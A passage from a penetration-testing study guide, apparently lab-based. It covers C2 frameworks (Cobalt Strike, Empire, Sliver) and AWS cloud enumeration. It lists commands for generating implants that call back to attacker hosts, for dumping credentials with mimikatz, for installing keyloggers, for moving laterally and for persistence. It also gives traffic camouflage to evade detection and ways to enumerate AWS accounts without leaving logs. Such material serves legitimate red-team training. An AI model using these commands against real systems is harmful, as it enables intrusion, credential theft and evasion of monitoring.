| **ConfuserEx Obfuscation** | Auto obfuscate code | Reduction of detection rate |
| **In-Memory Execution** | Run in memory without touch disk | More Stealth |

---

## 16.3 Cobalt Strike

Cobalt Strike is a commercial penetration testing and adversary simulation tool developed by Fortra (formerly HelpSystems). The license price starts at $3,500.
### 16.3.1 Infrastructure Setup

**Scenario:** Setting up Team Server and configuring Cobalt Strike for Red Team operations.

**Problem:** The need for a powerful C2 infrastructure with multi-operator collaboration capability.

**Solution:** Start Team Server and connect clients.

| Order | Explanation | Machine/server |
|-------|-------|-----------|
| `./teamserver 10.10.10.10 password123` | Setting up Team Server with IP and password | Cobalt Strike Server |
| `./cobaltstrike` | Running the Cobalt Strike client | Kali Linux (Attacker) |
| **Host:** `10.10.10.10` | IP Team Server | Cobalt Strike Client |
| **Port:** `50050` | Default port | Cobalt Strike Client |
| **User:** `operator1` | operator name | Cobalt Strike Client |
| **Password:** `password123` | password | Cobalt Strike Client |

**Note:** Team Server listens on TCP port 50050.

---

### 16.3.2 Listeners and Beacons

**Scenario:** Create a listener and generate a Beacon payload to access the target system.

**Problem:** Need for stealthy payload with advanced C2 capabilities.

**Solution:** Using Beacon payload with Malleable C2 profile.

| Command/Action | Explanation | Machine/server |
|-------------|-------|-----------|
| **Cobalt Strike → Listeners** | Management of listeners | Cobalt Strike Client |
| **Add** | Add new listener | Cobalt Strike Client |
| **Payload:** `Beacon HTTP` | Beacon type selection | Cobalt Strike Client |
| **HTTP Hosts:** `10.10.10.10` | C2 server address | Cobalt Strike Client |
| **HTTP Port:** `80` | HTTP port | Cobalt Strike Client |
| **Save** | Save the listener | Cobalt Strike Client |
| **Attacks → Packages → Windows Executable** | Generate executable file | Cobalt Strike Client |
| **Listener:** `http` | Select listener | Cobalt Strike Client |
| **Output:** `Windows EXE` | Output type | Cobalt Strike Client |
| **Generate** | Payload generation | Cobalt Strike Client |

**Note:** Beacon has the capabilities of sleep, jitter and multiple communication channels.

---

### 16.3.3 Malleable C2 Profile

**Scenario:** C2 traffic customization for blending with normal network traffic.

**Problem:** The need for evasion from NIDS and traffic analysis.

**Solution:** Using Malleable C2 to change network indicators.

| Command/Action | Explanation | Machine/server |
|-------------|-------|-----------|
| **Cobalt Strike → Malleable C2 Profile** | Upload custom profile | Cobalt Strike Client |
| `set sample_name "jquery";` | Renaming in HTTP headers | Malleable C2 Profile |
| `http-get { set uri "/jquery-3.3.1.min.js"; }` | Change URI to JS file format | Malleable C2 Profile |
| `http-post { set uri "/jquery-3.3.2.min.js"; }` | Change the POST URI | Malleable C2 Profile |
| **Reload** | Reload profile | Cobalt Strike Client |

**Note:** Malleable C2 provides the possibility to change JA3 fingerprint, URI structure and request/response format.

---

### 16.3.4 Post-Exploitation with Beacon

**Scenario:** Execution of post-exploitation commands through Beacon.

**Problem:** Need for privilege escalation, lateral movement and persistence.

**Solution:** Use internal Beacon commands and post-exploitation modules.

| Order | Explanation | Machine/server |
|-------|-------|-----------|
| `sleep 10` | Set the beacon interval to 10 seconds | Beacon Console |
| `sleep 10 20` | sleep 10 seconds with 20% jitter | Beacon Console |
| `getuid` | Show current user | Beacon Console |
| `ps` | Show processes | Beacon Console |
| `mimikatz` | Mimikatz performance | Beacon Console |
| `mimikatz sekurlsa::logonPasswords` | Extract passwords with Mimikatz | Beacon Console |
| `hashdump` | Dump SAM hashes | Beacon Console |
| `getsyst` | Attempting to upgrade to SYSTEM | Beacon Console |
| `shell whoami` | Run the shell command | Beacon Console |
| `powershell whoami` | Run PowerShell | Beacon Console |
| `powershell-import /path/to/script.ps1` | Import the PowerShell script | Beacon Console |
| `execute-assembly /path/to/SharpHound.exe` | Run the .NET assembly | Beacon Console |
| `jump psexec 10.10.10.10` | Lateral movement with PsExec | Beacon Console |
| `jump winrm 10.10.10.10` | Lateral movement with WinRM | Beacon Console |
| `remote-exec wmi 10.10.10.10 command` | Remote implementation with WMI | Beacon Console |
| `spawnu 1234` | Spawn Beacon in another process | Beacon Console |
| `inject 1234 x64 /path/to/payload.dll` | DLL injection into the process | Beacon Console |
| `covertvpn` | Creating a covert VPN tunnel | Beacon Console |
| `socks 1080` | Setting up SOCKS proxy on port 1080 | Beacon Console |

---

### 16.3.5 Lateral Movement and Pivoting

| Order | Explanation | Usage scenario |
|-------|-------|---------------|
| `jump psexec64 target` | Lateral movement with PsExec | Admin access on the target |
| `jump winrm64 target` | Lateral movement with WinRM | The target has WinRM enabled |
| `jump wmi target` | Lateral movement with WMI | evasion from PsExec |
| `jump schtasks target` | Lateral movement with Scheduled Tasks | More Stealth |
| `link target` | Link to another Beacon | Peer-to-peer C2 |
| `unlink target` | broken link | C2 chain management |

---

### 16.3.6 Cobalt Strike vs Metasploit

| Feature | Cobalt Strike | Metasploit |
|-------|--------------|------------|
| **Price** | 3,500$+  | Free (Community) / Pro $2,000 |
| **Collaboration** | Multiple operators at the same time | limited |
| **Beacon** | Advanced stealthy payload | More diverse payloads |
| **Malleable C2** | ✅ complete | ❌ limited |
| **Team Server** | ✅ | ❌ |
| **Social Engineering** | ✅ Built-in | ❌ |
| **Reporting** | ✅ advanced | basic |

---

## 16.4 PowerShell Empire

PowerShell Empire is an open source post-exploitation framework that uses PowerShell (Windows) and Python (Linux/macOS). Developed by BC Security and available on Kali Linux.
### 16.4.1 Installation and Setup

**Scenario:** Installing and running Empire on Kali Linux.

**Problem:** Requires a free post-exploitation framework with PowerShell capabilities.

**Solution:** Install Empire from repository or Docker.

| Order | Explanation | Machine/server |
|-------|-------|-----------|
| `sudo apt install powershell-empire` | Install from Kali repository | Kali Linux (Attacker) |
| `sudo powershell-empire server` | Setting up Empire server | Kali Linux (Attacker) |
| `sudo powershell-empire client` | Launch Empire client | Kali Linux (Attacker) |
| `git clone https://github.com/BC-SECURITY/Empire` | Clone the new repository | Kali Linux (Attacker) |
| `sudo ./setup/install.sh` | Installation with script | Kali Linux (Attacker) |
| `docker pull empireproject/empire` | Pull the Docker image | Kali Linux (Attacker) |

---

### 16.4.2 Listeners and Stagers

**Scenario:** Create an HTTP listener and generate a stager to run on the target.

**Problem:** Need to create C2 channel and payload for Windows system.

**Solution:** Using uselistener and usestager in Empire.

| Order | Explanation | Machine/server |
|-------|-------|-----------|
| `uselistener http` | HTTP listener selection | Empire Client |
| `set Name MyListener` | Set listener name | Empire Client |
| `set Host http://10.10.10.10:80` | Address setting C2 | Empire Client |
| `set Port 80` | Port setting | Empire Client |
| `execute` | Listener execution | Empire Client |
| `usestager windows/launcher_bat` | Select batch stager | Empire Client |
| `set Listener MyListener` | Connect to listener | Empire Client |
| `generate` | Payload generation | Empire Client |
| `usestager windows/launcher_ps1` | Select the PowerShell stager | Empire Client |
| `usestager windows/dll` | Select stager DLL | Empire Client |
| `usestager windows/macro` | Select stager macro | Empire Client |

**Note:** Empire uses the PowerShell agent without the need for powershell.exe.

---

### 16.4.3 Agents and Modules

**Scenario:** Management of agents and implementation of post-exploitation modules.

**Problem:** The need to collect information, privilege escalation and lateral movement.

**Solution:** Using interact and usemodule in Empire.

| Order | Explanation | Machine/server |
|-------|-------|-----------|
| `agents` | Display the list of active agents | Empire Client |
| `interact <agent_name>` | Interaction with a specific agent | Empire Client |
| `info` | Show agent information | Empire Client |
| `shell whoami` | Run the shell command | Empire Client |
| `powershell whoami` | Run PowerShell | Empire Client |
| `usemodule collection/screenshot` | taking a screenshot | Empire Client |
| `usemodule collection/keylogger` | Install keylogger | Empire Client |
| `usemodule credentials/mimikatz/logonpasswords` | Mimikatz performance | Empire Client |
| `usemodule credentials/mimikatz/lsadump` | Dump LSA secrets | Empire Client |
| `usemodule privesc/powerup/allchecks` | Review of escalation vectors | Empire Client |
| `usemodule privesc/bypassuac` | Bypass UAC | Empire Client |
| `usemodule lateral_movement/invoke_psexec` | Lateral movement with PsExec | Empire Client |
| `usemodule lateral_movement/invoke_wmi` | Lateral movement with WMI | Empire Client |
| `usemodule persistence/userland/registry` | Create persistence | Empire Client |
| `usemodule persistence/elevated/schtasks` | Persistence with scheduled task | Empire Client |
| `back` | Return to the previous menu | Empire Client |
| `exit` | Exit from the agent | Empire Client |

---

### 16.4.4 Advanced Features (continued)

| Ability | Explanation | Application |
|--------|-------|--------|
| **In-Memory PowerShell** | Running PowerShell without powershell.exe | Evasion of logging |
| **Python Agents** | Agent for Linux and macOS | Multi-platform |
| **Modular Architecture** | Extensible modules | Flexibility |
| **Encrypted Communication** | Encrypted communication | Security |
| **Obfuscation** | Auto Obfuscate | AV Evasion |

---

### 16.4.5 Empire vs Cobalt Strike vs Metasploit

| Feature | Empire | Cobalt Strike | Metasploit |
|-------|--------|--------------|------------|
| **Price** | free  | 3,500$+  | Free/Pro |
| **source** | Open Source | Commercial | Open Source/Commercial |
| **Language** | PowerShell/Python | C# | Ruby |
| **Agent** | PowerShell/Python | Beacon | diverse |
| **Collaboration** | Single User | Multi-Operator | limited |
| **Malleable C2** | ❌ | ✅ | ❌ |
| **Team Server** | ❌ | ✅ | ❌ |
| **Stealth** | good | great | average |
| **Support** | Community | Commercial | Community/Commercial |

---

## 16.5 General comparison of four frameworks

| Criterion | Metasploit | Covenant | Cobalt Strike | PowerShell Empire |
|-------|-----------|----------|---------------|-------------------|
| **Type** | Exploit Framework | C2 Framework | Adversary Simulation | Post-Exploitation |
| **Price** | free | free | 3,500$+ | free |
| **difficulty learning** | average | easy | average | average |
| **GUI** | ❌ (Armitage) | ✅ | ✅ | ❌ |
| **CLI** | ✅ | ❌ | ❌ | ✅ |
| **Best For** | Exploitation | Red Team C2 | Advanced Red Team | PowerShell Attacks |
| **Evasion** | average | good | great | good |
| **Documentation** | great | good | Excellent (Commercial) | good |

---

## 16.6 Framework selection recommendation

| Scenario | The proposed framework | The reason |
|--------|-----------------|------|
| Start learning penetration testing | **Metasploit** | Great documentation, great community, free |
| Professional Red Team operations | **Cobalt Strike** | Stealth, collaboration, Malleable C2 |
| Limited budget Red Team | **Covenant** | Free, GUI, C# based |
| PowerShell-based attacks | **PowerShell Empire** | PowerShell native, obfuscation |
| APT simulation | **Cobalt Strike** + **Empire** | Combining stealth and PowerShell |

---




## 16.7 Choice C2 — Comparison table

| Framework | Protocol | Advantage | Suitable for |
|---|---|---|---|
| Metasploit | TCP/HTTP/HTTPS | Ready-made, simple modules | Practice, OSCP |
| Cobalt Strike | Beacon (HTTP/DNS/SMB/TCP) | Malleable C2, TeamServer | Professional Red Team |
| Sliver | mTLS/WireGuard/HTTP/DNS | Open-source, multi-platform Implant | Modern Red Team |
| Havoc | HTTP/SMB | Demon, profileable | Replace CS |
| Mythic | HTTP/WS | Multiple agents, UI | Big teams |
| Covenant | HTTP | .NET Grunt | Windows environment |
| Empire | HTTP | PowerShell | Post-Exploitation |

## 16.8 Sliver — Quick launch

```bash
# server
sliver-server
# Inside the console
mtls --lhost 0.0.0.0 --lport 8888
https --lhost 0.0.0.0 --lport 443 --domain cdn.corp.local
# Implant making
generate --mtls 10.10.14.5:8888 --os windows --arch amd64 --format exe --save /tmp/impl.exe
generate --http https://cdn.corp.local --os linux --format elf --save /tmp/impl
# Management
sessions
use <session-id>
info
shell
upload /tmp/tool /tmp/tool
```

## 16.9 Redirector and OPSEC

```text
# Proposed architecture
Victim → CDN/Domain Fronting → Nginx Redirector → Team Server
                              ↘ 403 for unauthorized IPs / Invalid User-Agent

# Nginx as Redirector
server {
    listen 443 ssl;
    server_name cdn.corp.local;
    location / {
        if ($http_user_agent !~ "Mozilla") { return 403; }
        proxy_pass https://teamserver:443;
        proxy_set_header Host $host;
    }
}
```

```text
# OPSEC checklist
□ Appropriate Age/Reputation domains (not newly registered)
□ Valid TLS certificate (Let's Encrypt) + HSTS
□ Traffic profile similar to real application (jQuery/API)
□ Logical Jitter and Sleep (not Beacon every 1 second)
□ Remove characteristic headers (Meterpreter/CS default)
□ Not using the same Payload in several operations
□ Separation of Infrastructure: Phishing ≠ C2 ≠ Exfil
□ Kill Switch and clean up at the end
```

```bash
# Check traffic signature
sudo tcpdump -i any -n -A 'tcp port 443' | head -50
# TLS Fingerprint
ja3 -c 100 -i eth0
```

## 16.10 Post-Exploitation with Beacon — Work Order

```text
1. Situational Awareness: whoami, hostname, domain, ipconfig, AV/EDR
2. Privilege Check: whoami /priv, whoami /groups
3. Persistence (if allowed): Scheduled Task, Service, Registry Run
4. Credential Access: LSASS, SAM, DPAPI, Browser
5. Discovery: network, share, session, GPO
6. Lateral: WinRM/WMI/SMB/PsExec
7. Collection & Exfil: Only data within agreed scope
8. Cleanup: remove Implant, Task, Service, files
```

**NOTE:** In real environment, each Beacon is an effect on EDR/SIEM. Before any action, weigh the value of information against the risk of detection and always have a way back.


# 17. Cloud and Container — AWS, Azure, GCP, Kubernetes

## 17.1 Enumerating AWS Cloud Infrastructure

**General scenario:** You are a penetration tester who needs to discover and quantify an organization's AWS infrastructure. First, you start from the outside (without authentication), then you enter the account with the obtained credentials and check the access level and IAM resources.

---

## 17.2 Reconnaissance of Cloud Resources on the Internet

**Scenario:** You only have the domain name corp.example and you want to find out if this organization uses AWS or not.

### 17.2.1 Domain and Subdomain Reconnaissance

**Scenario:** You want to know if corp.example is hosted on AWS and what services it has.

| Command                                                 | Explanation                                             | Where is it performed?             | Why does it work?                                                                                     |
| ------------------------------------------------------- | ------------------------------------------------- | ------------------------- | ------------------------------------------------------------------------------------------------- |
| `host -t ns corp.example`                               | Query NS (Name Server) records of the domain          | Your local Kali Linux machine | To find authoritative DNS servers - the aws-dns name indicates that AWS Route53 is being used |
| `whois awsdns-00.com \| grep "Registrant Organization"` | Whois lookup for aws-dns domain registrar         | Your local Kali Linux machine | To verify that AWS actually owns the DNS servers                                                     |
| `host www.corp.example`                                 | Getting the public IP address of the website                       | Your local Kali Linux machine | To find the IP of the web server                                                                         |
| `host 52.70.117.69`                                     | reverse DNS lookup on IP                         | Your local Kali Linux machine | To find out which AWS service IP belongs to (ec2-...amazonaws.com)                           |
| `whois 52.70.117.69 \| grep "OrgName"`                  | whois on IP to find owner                  | Your local Kali Linux machine | To verify that the IP belongs to Amazon Technologies Inc                                          |
| `dnsenum corp.example --threads 100`                    | Automatic DNS enumeration tool including brute force subdomain | Your local Kali Linux machine | To discover more DNS subdomains and information                                                          |
```
A
AAAA
MX
TXT
NS
CNAME
SOA
```
**Result:** We found out that corp.example is managed by Route53 and the website is hosted on EC2 instance in AWS.

---

### 17.2.2 Service-specific Domains

**Scenario:** You check the website and realize that the images are loaded from the S3 bucket. Then you try to find other buckets.

| Command                                                                                                                                         | Explanation                                       | Where is it performed?             | Why does it work?                                          |
| ----------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------- | ------------------------- | ------------------------------------------------------ |
| `curl -s www.corp.example`                                                                                                                      | Getting the HTML source of the site without progress bar      | Your local Kali Linux machine | To check the content of the site and find the URL of the resources           |
| `sudo apt update`                                                                                                                               | Update the list of packages                    | Your local Kali Linux machine | To prepare to install the cloud-enum tool                   |
| `sudo apt install cloud-enum`                                                                                                                   | Install the cloud-enum tool                        | Your local Kali Linux machine | For the multivariate enumeration tool                         |
| `cloud_enum --help`                                                                                                                             | Show help for the cloud_enum tool              | Your local Kali Linux machine | To understand how to use the tool                      |
| `cloud_enum -k corp-assets-public-a1b2c3 --quickscan --disable-azure --disable-gcp`                                                      | Quick scan of S3 bucket with specific keyword      | Your local Kali Linux machine | To verify that the tool works and find the public bucket       |
| `for key in "public" "private" "dev" "prod" "development" "production"; do echo "corp-assets-$key-a1b2c3"; done \| tee /tmp/keyfile.txt` | Creating a dictionary file with possible bucket names | Your local Kali Linux machine | To brute force bucket names based on the naming pattern |
| `cloud_enum -kf /tmp/keyfile.txt -qs --disable-azure --disable-gcp`                                                                             | Scan with custom dictionary file                 | Your local Kali Linux machine | To find other buckets with the same pattern          |
Naming Convention
```
bucket-name.s3.amazonaws.com
```
```
```

Bucket situation:
	NoSuchBucket
	AccessDenied
	ListBucketResult

**Result:** Found public bucket corp-assets-public-a1b2c3 whose content list was public. The private bucket corp-assets-private-a1b2c3 also existed but was not accessible.

---

## 17.3 Reconnaissance via Cloud Service Provider's API

**Scenario:** You now want to collect more information through the AWS API with the AWS credentials (which you received at the beginning of the lab). This is a simulation of an attack from an external AWS account.

### 17.3.1 Publicly Shared Resources

**Scenario:** With attacker credentials, you are looking for public AWS resources (AMIs, snapshots) that may belong to a corp.

| Command                                                                                                             | Explanation                                       | Where is it performed?                                   | Why does it work?                                                                            |
| ------------------------------------------------------------------------------------------------------------------- | ------------------------------------------- | ----------------------------------------------- | ---------------------------------------------------------------------------------------- |
| `aws --profile attacker ec2 describe-images --owners amazon --executable-users all`                                 | List all public AMIs owned by Amazon | Your local Kali Linux machine (with attacker profile) | To see sample output of public AMIs                                                      |
| `aws --profile attacker ec2 describe-images --executable-users all --filters "Name=description,Values=*corp*"` | Search for AMI with the word corp in the description | Your local Kali Linux machine (with attacker profile) | To find AMIs owned by corp - the result was empty                               |
| `aws --profile attacker ec2 describe-images --executable-users all --filters "Name=name,Values=*corp*"`        | Search for AMIs with the word corp in the name         | Your local Kali Linux machine (with attacker profile) | To find corp AMIs - Found an AMI and got Account ID (123456789012) |
| `aws --profile attacker ec2 describe-snapshots --filters "Name=description,Values=*corp*"`                     | EBS snapshot search with the word corp       | Your local Kali Linux machine (with attacker profile) | To find public snapshots - the result was empty                                       |

**Result:** The target Account ID (123456789012) was found via a public AMI.

---

### 17.3.2 Obtaining Account IDs from S3 Buckets

**Scenario:** Suppose the AMI was not public. How to find the Account ID from a public S3 bucket? Using brute force on Account ID number with IAM policy condition.

| Command                                                                                                                          | Explanation                                             | Where is it performed?                                   | Why does it work?                                                        |
| -------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------- | ----------------------------------------------- | -------------------------------------------------------------------- |
| `curl -s www.corp.example \| grep -o -P 'corp-assets-public-\w{8}'`                                                         | Extracting the name of the bucket from the HTML source of the site              | Your local Kali Linux machine                       | to find generic bucket name (with random string)                     |
| `aws --profile attacker s3 ls corp-assets-public-kaykoour`                                                                  | List public bucket content                     | Your local Kali Linux machine (with attacker profile) | To verify public access to the bucket                                    |
| `aws --profile attacker iam create-user --user-name enum`                                                                        | Create a new IAM user named "enum"                 | Your local Kali Linux machine (with attacker profile) | To create a user whose conditional policies are tested                     |
| `aws --profile attacker iam create-access-key --user-name enum`                                                                  | Creation of access key for enum user                   | Your local Kali Linux machine (with attacker profile) | To get user credentials enum                                 |
| `aws configure --profile enum`                                                                                                   | Configure AWS CLI with "enum" profile                | Your local Kali Linux machine                       | To use enum user credentials                            |
| `aws sts get-caller-identity --profile enum`                                                                                     | Enum user authentication                             | Your local Kali Linux machine (with enum profile)     | To check that the user enum is configured correctly                        |
| `aws --profile enum s3 ls corp-assets-private-kaykoour`                                                                     | Private bucket list test with enum user (without policy) | Your local Kali Linux machine (with enum profile)     | To show that the user without policy cannot see the private bucket |
| `nano policy-s3-read.json`                                                                                                       | Creating policy JSON file                             | Your local Kali Linux machine                       | To write policy with Account ID condition start with "0"                      |
| `cat -n policy-s3-read.json`                                                                                                     | Display policy content                               | Your local Kali Linux machine                       | To verify the content of policy                                             |
| `aws --profile attacker iam put-user-policy --user-name enum --policy-name s3-read --policy-document file://policy-s3-read.json` | Apply policy to enum user                        | Your local Kali Linux machine (with attacker profile) | To test the Account ID condition starting with "0"                                  |
| `aws --profile attacker iam list-user-policies --user-name enum`                                                                 | List of enum user policies                        | Your local Kali Linux machine (with attacker profile) | To confirm the application of policy                                              |
| `aws --profile enum s3 ls corp-assets-private-kaykoour`                                                                     | Access test with condition "0*"                            | Your local Kali Linux machine (with enum profile)     | AccessDenied - means Account ID does not start with 0                       |
| `nano policy-s3-read.json`                                                                                                       | Edit policy to test "1*"                       | Your local Kali Linux machine                       | to change the condition to start with "1"                                        |
| `aws --profile attacker iam put-user-policy --user-name enum --policy-name s3-read --policy-document file://policy-s3-read.json` | Modified policy application                            | Your local Kali Linux machine (with attacker profile) | To test the Account ID condition starting with "1"                                  |
| `aws --profile enum s3 ls corp-assets-private-kaykoour`                                                                     | Access test with condition "1*"                            | Your local Kali Linux machine (with enum profile)     | Success - means Account ID starts with 1!                             |

**Result:** With brute force digit by digit, the complete Account ID (123456789012) can be discovered. This technique can also be implemented from the s3-account-search tool.

---

### 17.3.3 Enumerating IAM Users in Other Accounts

**Scenario:** Now that you have the Account ID, you want to see what users and IAM roles exist in the target account.

| Command                                                                                                                                                                                     | Explanation                                      | Where is it performed?                                   | Why does it work?                                      |
| ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------ | ----------------------------------------------- | -------------------------------------------------- |
| `aws --profile attacker s3 mb s3://corp-dummy-bucket-$RANDOM-$RANDOM-$RANDOM`                                                                                                          | Creating a dummy S3 bucket                       | Your local Kali Linux machine (with attacker profile) | To test the existence of cloudadmin user with policy principal |
| `nano grant-s3-bucket-read.json`                                                                                                                                                            | Creating a policy to grant access to a specific user | Your local Kali Linux machine                       | To test the existence of the cloudadmin user in the target account        |
| `cat grant-s3-bucket-read.json`                                                                                                                                                             | Display policy                               | Your local Kali Linux machine                       | To verify content                                   |
| `aws --profile attacker s3api put-bucket-policy --bucket corp-dummy-bucket-28967-25641-13328 --policy file://grant-s3-bucket-read.json`                                                | Apply policy to bucket                     | Your local Kali Linux machine (with attacker profile) | Success = cloudadmin user exists                |
| `cp grant-s3-bucket-read.json grant-s3-bucket-read-userDoNotExist.json`                                                                                                                     | Copy policy to test non-existent user          | Your local Kali Linux machine                       | To create a policy with an invalid user                  |
| `nano grant-s3-bucket-read-userDoNotExist.json`                                                                                                                                             | Edit policy for nonexistent user       | Your local Kali Linux machine                       | To test the invalid user                             |
| `cat grant-s3-bucket-read-userDoNotExist.json`                                                                                                                                              | Modified policy display                     | Your local Kali Linux machine                       | To confirm                                         |
| `aws --profile attacker s3api put-bucket-policy --bucket corp-dummy-bucket-28967-25641-13328 --policy file://grant-s3-bucket-read-userDoNotExist.json`                                 | Apply policy with invalid user              | Your local Kali Linux machine (with attacker profile) | MalformedPolicy error = user does not exist!           |
| `echo -n "lab_admin\nsecurity_auditor\ncontent_creator\nstudent_access\nlab_builder\ninstructor\nnetwork_config\nmonitoring_logging\nbackup_restore\ncontent_editor" > /tmp/role-names.txt` | Creating a list of possible roles                  | Your local Kali Linux machine                       | To brute force the names of the roles                        |
| `sudo apt update`                                                                                                                                                                           | Update packages                        | Your local Kali Linux machine                       | To install pacu                                      |
| `sudo apt install pacu`                                                                                                                                                                     | Install the pacu tool                             | Your local Kali Linux machine                       | For automatic IAM enumeration                        |
| `pacu -h`                                                                                                                                                                                   | Show pacu guide                         | Your local Kali Linux machine                       | To find out how to use                           |
| `pacu`                                                                                                                                                                                      | Running pacu in interactive mode                  | Your local Kali Linux machine                       | To start a new session                             |
| `import_keys attacker`                                                                                                                                                                      | Enter the attacker's credentials in pacu  | Inside pacu interactive                           | To use credentials in pacu              |
| `ls`                                                                                                                                                                                        | List of pacu modules                        | Inside pacu interactive                           | To find the enum_roles module                    |
| `help iam__enum_roles`                                                                                                                                                                      | Show enum_roles module help             | Inside pacu interactive                           | To understand the parameters of the module                       |
| `run iam__enum_roles --word-list /tmp/role-names.txt --account-id 123456789012`                                                                                                             | Implementation of role count module                   | Inside pacu interactive                           | To find the IAM roles on the target account            |

**Result:** The role of lab_admin was found and you can even assume and get temporary credentials!

---

## 17.4 Initial IAM Reconnaissance

**Scenario:** You have obtained the credentials of a target user. Now you need to understand what access you have and what user/role you are.

### 17.4.1 Examining Compromised Credentials

| Command                                                                                                                          | Explanation                                        | Where is it performed?                                    | Why does it work?                                                                |
| -------------------------------------------------------------------------------------------------------------------------------- | -------------------------------------------- | ------------------------------------------------ | ---------------------------------------------------------------------------- |
| `aws configure --profile target`                                                                                                 | Configure AWS CLI with target credentials    | Your local Kali Linux machine                        | To save the credentials written on the line                                       |
| `aws --profile target sts get-caller-identity`                                                                                   | Getting target user identity information              | Your local Kali Linux machine (with target profile)    | To find out Account ID, identity type, and user name (clouddesk-plove)          |
| `aws configure --profile challenge`                                                                                              | Configure AWS CLI with challenge credentials | Your local Kali Linux machine                        | To simulate an attack from an external account                                           |
| `aws --profile challenge sts get-access-key-info --access-key-id AKIAQOMAIGYUVEHJ7WXM`                                           | Getting Account ID from Access Key ID        | Your local Kali Linux machine (with challenge profile) | For stealthy recon - this event is logged in the attacker's account, not the target's         |
| `aws --profile target lambda invoke --function-name arn:aws:lambda:us-east-1:123456789012:function:nonexistent-function outfile` | Calling a missing Lambda function             | Your local Kali Linux machine (with target profile)    | To extract identity information from the error message (without logging in CloudTrail event history) |
| `aws --profile target sts get-caller-identity --region us-east-2`                                                                | get-caller-identity in another region           | Your local Kali Linux machine (with target profile)    | To check in which region the event is logged                               |

**Result:** Three stealthy ways to find out identity without creating detectable logs: get-access-key-info from external account, abuse error messages, and use inactive regions.

---

### 17.4.2 Scoping IAM permissions

**Scenario:** Now you need to understand exactly what access you have.

| Command                                                                                                                     | Explanation                                 | Where is it performed?                                 | Why does it work?                                                   |
| --------------------------------------------------------------------------------------------------------------------------- | ------------------------------------- | --------------------------------------------- | --------------------------------------------------------------- |
| `aws --profile target iam list-user-policies --user-name clouddesk-plove`                                                   | The list of inline user policies          | Your local Kali Linux machine (with target profile) | To check direct user policies - it was empty                   |
| `aws --profile target iam list-attached-user-policies --user-name clouddesk-plove`                                          | The list of managed policies connected to the user | Your local Kali Linux machine (with target profile) | To find connected policies - deny_challenges_access found |
| `aws --profile target iam list-groups-for-user --user-name clouddesk-plove`                                                 | List of user groups                   | Your local Kali Linux machine (with target profile) | To find the support group                                     |
| `aws --profile target iam list-group-policies --group-name support`                                                         | List of inline group policies           | Your local Kali Linux machine (with target profile) | To check group policies - it was empty                           |
| `aws --profile target iam list-attached-group-policies --group-name support`                                                | List of managed group policies          | Your local Kali Linux machine (with target profile) | To find the SupportUser policy                               |
| `aws --profile target iam list-policy-versions --policy-arn "arn:aws:iam::aws:policy/job-function/SupportUser"`             | List of policy versions                  | Your local Kali Linux machine (with target profile) | to find the latest version (v8)                                  |
| `aws --profile target iam get-policy-version --policy-arn arn:aws:iam::aws:policy/job-function/SupportUser --version-id v8` | Getting the policy text version v8              | Your local Kali Linux machine (with target profile) | To understand exactly what actions are allowed                       |

**Result:** The clouddesk-plove user is a member of the support group that has the SupportUser policy - read-only access to many services.

---

## 17.5 IAM Resources Enumeration

**Scenario:** With the read-only access you have, you start counting IAM resources in the account.

### 17.5.1 Choosing Between a Manual or Automated Enumeration Approach

**NOTE:** Theory discussion only - no specific instructions.

---

### 17.5.2 Enumerating IAM Resources

| Command                                                                                                                                            | Explanation                                | Where is it performed?                                 | Why does it work?                                                                   |
| -------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------ | --------------------------------------------- | ------------------------------------------------------------------------------- |
| `aws --profile target iam get-policy-version --policy-arn arn:aws:iam::aws:policy/job-function/SupportUser --version-id v8 \| grep "iam"`          | Filtering IAM actions from policy  | Your local Kali Linux machine (with target profile) | To find out what IAM actions are allowed                                        |
| `aws --profile target iam help \| grep -E "list-\|get-\|generate-"`                                                                                | List of allowed IAM subcommands         | Your local Kali Linux machine (with target profile) | To see all applicable IAM commands                                             |
| `aws --profile target iam get-account-summary \| tee account-summary.json`                                                                         | Get IAM account summary                | Your local Kali Linux machine (with target profile) | To see the number of users, roles, groups and MFA status                            |
| `aws --profile target iam list-users \| tee users.json`                                                                                            | List of all IAM users                 | Your local Kali Linux machine (with target profile) | To count users                                                              |
| `aws --profile target iam list-groups \| tee groups.json`                                                                                          | List of all IAM groups                | Your local Kali Linux machine (with target profile) | To count groups                                                              |
| `aws --profile target iam list-roles \| tee roles.json`                                                                                            | List of all IAM roles                 | Your local Kali Linux machine (with target profile) | To count roles                                                               |
| `aws --profile target iam list-policies --scope Local --only-attached \| tee policies.json`                                                        | List of connected local managed policies    | Your local Kali Linux machine (with target profile) | To find custom policies                                                |
| `aws --profile target iam get-account-authorization-details --filter User Group LocalManagedPolicy Role \| tee account-authorization-details.json` | Get complete authorization details      | Your local Kali Linux machine (with target profile) | To get all IAM information in one request (stealthier)                           |
| `aws --profile target iam list-attached-user-policies --user-name clouddesk-plove`                                                                 | The list of policies connected to the target user | Your local Kali Linux machine (with target profile) | To review user policies                                              |
| `aws --profile target iam list-policy-versions --policy-arn arn:aws:iam::12345678912:policy/deny_challenges_access`                                | Test list of policy versions             | Your local Kali Linux machine (with target profile) | To show explicit deny - we got an error!                                      |
| `aws --profile target iam get-account-authorization-details --filter LocalManagedPolicy`                                                           | Getting details of local policies         | Your local Kali Linux machine (with target profile) | To bypass deny and see the deny_challenges_access policy through another action! |

**Result:** With get-account-authorization-details we were able to see the policy that was forbidden to read directly - this is an important bypass!

---

### 17.5.3 Processing API Response data with JMESPath

| Command                                                                                                                                                                                                    | Explanation                                  | Where is it performed?                                 | Why does it work?                             |
| ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | -------------------------------------- | --------------------------------------------- | ----------------------------------------- |
| `aws --profile target iam get-account-authorization-details --filter User`                                                                                                                                 | Get user details                   | Your local Kali Linux machine (with target profile) | To prepare data for JMESPath        |
| `aws --profile target iam get-account-authorization-details --filter User --query "UserDetailList[].UserName"`                                                                                             | Filter only usernames             | Your local Kali Linux machine (with target profile) | For JMESPath - get all usernames     |
| `aws --profile target iam get-account-authorization-details --filter User --query "UserDetailList[0].[UserName,Path,GroupList]"`                                                                           | Getting some fields from the first user          | Your local Kali Linux machine (with target profile) | For JMESPath with array output             |
| `aws --profile target iam get-account-authorization-details --filter User --query "UserDetailList[0].{Name: UserName,Path: Path,Groups: GroupList}"`                                                       | Get multiple fields by name            | Your local Kali Linux machine (with target profile) | For JMESPath with object output            |
